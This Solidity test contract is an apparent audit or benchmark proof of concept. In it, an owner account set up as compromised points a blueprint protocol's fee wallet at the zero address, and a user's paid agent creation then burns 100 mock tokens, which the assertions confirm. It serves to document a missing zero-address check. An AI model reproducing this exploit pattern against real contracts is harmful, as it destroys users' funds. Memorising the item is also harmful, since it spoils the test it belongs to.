// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9012_L06_r1 is ExhibitHarness {
    address internal attackerOwner;
    address internal user;
    address internal constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() internal {
        attackerOwner = vm.addr(0xB0B);
        user = vm.addr(0xC0FFEE);

        // Owner configures a supported payment token and a nonzero create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Ownership moves to the attacker owner (compromised/mistaken admin)
        blueprint.transferOwnership(attackerOwner);

        // User funds and approves the protocol for normal paid agent creation
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();

        _victim(user);
        _attacker(attackerOwner);
        _protocol(FEE_WALLET);
        _measureToken(address(mockToken));

        // Attacker owner zeroes the fee collection wallet (claimed to have no zero-address guard)
        vm.prank(attackerOwner);
        blueprint.setFeeCollectionWalletAddress(address(0));

        uint256 userBefore = mockToken.balanceOf(user);

        // User performs a normal paid agent creation; fee should be sent to address(0)
        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "https://app.crestal.network", address(mockToken)
        );

        // Harmful outcome: call succeeds and the fee is permanently burned/locked at address(0)
        assertTrue(requestID != bytes32(0), "agent creation failed");
        assertEq(userBefore - mockToken.balanceOf(user), 100e18, "user did not pay fee");
        assertEq(mockToken.balanceOf(address(0)), 100e18, "fee not burned to zero address");
        assertEq(mockToken.balanceOf(FEE_WALLET), 0, "fee wallet unexpectedly received fees");
    }
}
